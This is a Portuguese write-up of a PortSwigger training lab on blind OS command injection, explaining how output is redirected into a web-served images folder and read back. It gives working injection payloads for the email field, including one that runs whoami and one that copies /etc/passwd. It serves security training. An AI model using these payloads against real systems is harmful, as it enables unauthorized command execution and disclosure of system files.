# Lab 03 — Blind OS command injection with output redirection

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirect
**Categoria:** OS Command Injection

## Objetivo
Executar `whoami` e ver o resultado redirecionando o output para um arquivo em um diretório servido estaticamente, depois lendo o arquivo via parâmetro de imagem.

## Vulnerabilidade
A injeção existe no parâmetro `email` mas não há output visível. O servidor tem um diretório com permissão de escrita acessível via web (`/var/www/images/`). Redirecionar o output do comando para esse diretório permite ler os resultados via uma requisição GET normal.

## Passos para resolver
1. Interceptar o formulário de feedback e localizar o parâmetro `email`.
2. Enviar o Passo 1 para escrever o resultado de `whoami` em um arquivo.
3. Acessar o arquivo via `GET /image?filename=output.txt` para ler o conteúdo.

## Payload

**Passo 1 — Escrever o arquivo:**
```
email=test@test.com|| whoami > /var/www/images/output.txt ||
```

**Passo 2 — Ler o arquivo via parâmetro de imagem:**
```
GET /image?filename=output.txt
```

**Variação para exfiltrar outros dados:**
```
email=x|| cat /etc/passwd > /var/www/images/passwd.txt ||
```

## Por que funciona
O operador `>` do shell redireciona a saída padrão (stdout) do comando para um arquivo. O processo do servidor web normalmente tem permissão de escrita em `/var/www/images/` (diretório de imagens estáticas). Após escrever o arquivo, ele fica acessível via o endpoint de imagens que não valida o tipo de arquivo — apenas serve o conteúdo do caminho especificado em `filename`. Assim, output de comandos do SO é exfiltrado como se fosse uma imagem.
